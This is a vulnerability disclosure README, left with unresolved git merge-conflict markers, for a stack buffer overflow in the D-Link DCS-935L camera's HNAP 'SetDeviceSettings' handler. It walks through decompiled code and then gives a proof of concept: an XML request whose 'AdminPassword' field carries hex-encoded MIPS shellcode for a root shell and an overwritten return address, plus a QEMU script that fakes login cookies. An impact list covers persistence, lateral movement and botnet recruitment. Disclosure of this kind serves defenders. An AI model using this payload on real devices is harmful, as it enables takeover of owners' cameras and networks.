<<<<<<< HEAD
## Title: D-Link DCS-935L HNAP Service `SetDeviceSettings` Stack Buffer Overflow Vulnerability (RCE)

**BUG\_Author:** \[Your Username]

**Affected Version:** D-Link DCS-935L ≤ 1.10.01

**Vendor:** `http://www.dlink.com/`

**Software:** D-Link DCS-935L Firmware

**Vulnerability Files:**

- `/web/cgi-bin/hnap/hnap_service`

***

## Description:

This vulnerability exists in the HNAP service handler of the D-Link DCS-935L firmware. An attacker can exploit a flaw in `AESDecrypt` and its underlying decoding function by sending a specially crafted malicious XML request, triggering a stack-based buffer overflow and subsequently achieving Remote Code Execution (RCE).

### 1. Execution Flow

After the program starts from the `main` function, it routes into the `sub_402280` processing module.
Under normal business logic, the XML file indicates that user authentication is required. Once the program completes login authentication and successfully retrieves the **Private Key**, the execution flow proceeds to `sub_4021EC`. Here, the program allocates and executes the business logic for `SetDeviceSettings`.

### 2. Vulnerability Point

During the processing of `SetDeviceSettings`, the program extracts the value of the `<AdminPassword>` node from the XML and attempts to decrypt it using the newly acquired private key.
The relevant core decompiled pseudocode is as follows:

```c
// Extract the value of AdminPassword (hexadecimal string)
v22 = ixmlGetElementValueByTag(a1, "AdminPassword");

if ( !v22 ) 
    goto LABEL_38;

// Allocate a fixed-size stack buffer s_
memset(s_, 0, sizeof(s_));

// Call AESDecrypt to decrypt v22 and store the result in s_
AESDecrypt(a2, v22, s_);
```

### 3. In-Depth Analysis of AESDecrypt and Out-of-Bounds Copy (Root Cause)

Following into the `AESDecrypt` function, we find that it calls the underlying conversion function `sub_41B20C`:

```c
// a2 is the private key, v22 is the input password string, and s_ is the target stack buffer
int AESDecrypt(int a2, char *v22, char *s_) {
    // ...
    // p_src_1 originates from the input v22
    n_1 = sub_41B20C(p_src_1, (int)s_); 
    // ...
}
```



![1776843832577](README/1776843832577.png)

![1776843843473](README/1776843843473.png)

![1776843782906](README/1776843782906.png)



**There is a massive vulnerability here**: The `sub_41B20C` function **completely lacks length restriction** when copying and converting the input string. As long as an attacker inputs an excessively long string into `<AdminPassword>`, `sub_41B20C` will write it directly into the fixed-size stack buffer `s_` without any boundaries, resulting in a severe **Stack-based Buffer Overflow**.

### 4. God-Tier Assist: A "Decoder" that Bypasses XML Restrictions

![1776843987541](README/1776843987541.png)

In conventional exploitation, injecting binary Shellcode directly into XML is extremely difficult because XML parsers strictly limit input to alphanumeric and specific printable characters. Null bytes like `\x00` will immediately cause parsing failures.

However, the core function of `sub_41B20C` is to **convert visible hexadecimal characters into actual underlying Bytecode**. This creates a perfect exploitation condition for attackers!
An attacker simply needs to construct a hexadecimal string composed entirely of letters and numbers (e.g., `27bdffe0...`), and `sub_41B20C` will perfectly bypass all XML character filtering restrictions and "thoughtfully" restore them into executable MIPS machine code in memory.

### 5. Overflow and Gaining Shell (Exploitation)

Due to the two factors mentioned above (lack of length limitation + perfect bytecode restoration), an attacker can carefully craft a hexadecimal payload containing MIPS Shellcode and a malicious return address.
When `AESDecrypt` finishes execution and prepares to return, since the `$ra` (Return Address) on the stack has already been overwritten by our data, the control flow will be successfully hijacked to the injected Shellcode, ultimately obtaining a Root Shell on the device.

![1776844023260](README/1776844023260.png)

![1776844034044](README/1776844034044.png)



### 6. Vulnerability Impact

Triggering this vulnerability requires prior login to obtain Web administrator privileges. This vulnerability achieves a fatal Privilege Escalation from **"Application-layer configuration privileges"** to **"OS-level execution privileges"**, with its impact primarily manifesting as:

- **Obtaining Root Privileges**: Web administrators can only click around the UI (e.g., modifying Wi-Fi settings), but by exploiting this vulnerability to execute `system("/bin/sh")`, attackers directly gain the highest Root privileges of the Linux operating system, completely taking over the device hardware.
- **Persistence**: Attackers can modify underlying startup scripts (e.g., `/etc/init.d/`) or implant SSH keys. Even if the device owner notices an anomaly and **changes the Web login password**, attackers can still connect back to the device via the backdoor at any time.
- **Lateral Movement**: Home or enterprise routers/cameras are usually located deep within an intranet. After getting a Root Shell, attackers can use it as a jump server (proxy) to directly attack other devices on the intranet (such as NAS, personal computers, and servers).
- **Botnet**: Attackers can download and run malicious binary trojans (like Mirai variants), turning the device into a bot that silently launches large-scale DDoS attacks against external targets in the background, while the device owner sees everything as "normal" on the Web interface.

***

## Proof of Concept:

1. **Constructing a Malicious XML Request (`final_exploit.xml`)**
   Create a specially crafted XML file, inject the hex-encoded MIPS Shellcode (used to execute `system("/bin/sh")`) into the `<AdminPassword>` node, pad it with a large number of `41`s, and finally append the precise return address `2B28AC80` to overwrite `$ra`:

   ```xml
   <?xml version="1.0" encoding="utf-8"?> 
   <soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"> 
     <soap:Body> 
       <SetDeviceSettings xmlns="http://purenetworks.com/HNAP1/"> 
         <DeviceName>PwnedRouter</DeviceName> 
         <ChangePassword>true</ChangePassword> 
         <!-- Vulnerability trigger point: Due to the lack of length validation in sub_41B20C, the hexadecimal string here will be directly converted to bytecode, overflowing the stack buffer --> 
         <AdminPassword>27bdffe03c082f623508696eafa800103c092f7335296800afa9001427a400103c1900413739c5600320f809000000004141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141414141412B28AC80</AdminPassword> 
         <PresentationURL>http://localhost/</PresentationURL> 
       </SetDeviceSettings> 
     </soap:Body> 
   </soap:Envelope>
   ```

2. **Local QEMU Emulation and Execution Verification**
   Write the following Bash script to bypass early authentication checks via environment variables (providing a fake Session) and use QEMU to run the vulnerable CGI program:

   ```bash
   # Basic CGI environment variables
   export REQUEST_METHOD="POST" 
   
   # Hijack route: point to the SetDeviceSettings handler branch containing the vulnerability
   export SOAP_ACTION='"http://purenetworks.com/HNAP1/SetDeviceSettings"' 
   
   # Automatically calculate XML length
   export CONTENT_LENGTH=$(wc -c < final_exploit.xml) 
   
   # [Critical] Environment variables necessary to bypass early crashes (faking login state)
   export COOKIE="uid=123" 
   export HNAP_AUTH="FakeHash FakeTimestamp" 
   
   echo "[*] Setting environment variables..."
   echo "[*] Starting QEMU with gdbserver on port 1234..." 
   
   # QEMU User mode automatically passes exported environment variables to the emulated guest program
   ./qemu-mips-static -g 1234 /web/cgi-bin/hnap/hnap_service < final_exploit.xml
   ```

3. **Exploitation Result**
   The program triggers a stack overflow when parsing and processing `AdminPassword`. Since `$ra` is overwritten, the program flow will jump to our machine code pre-arranged at `0x2B28AC80`. At this point, the device is successfully compromised, returning a high-privilege interactive Shell.
=======
# DCS-935L-HNAP-Service-CVE
This vulnerability exists in the HNAP service handler of the D-Link DCS-935L firmware. An attacker can exploit a flaw in `AESDecrypt` and its underlying decoding function by sending a specially crafted malicious XML request, triggering a stack-based buffer overflow and subsequently achieving Remote Code Execution (RCE).
>>>>>>> 58e7f0f03e32b1d29dc6fc5645a502ec347899d4
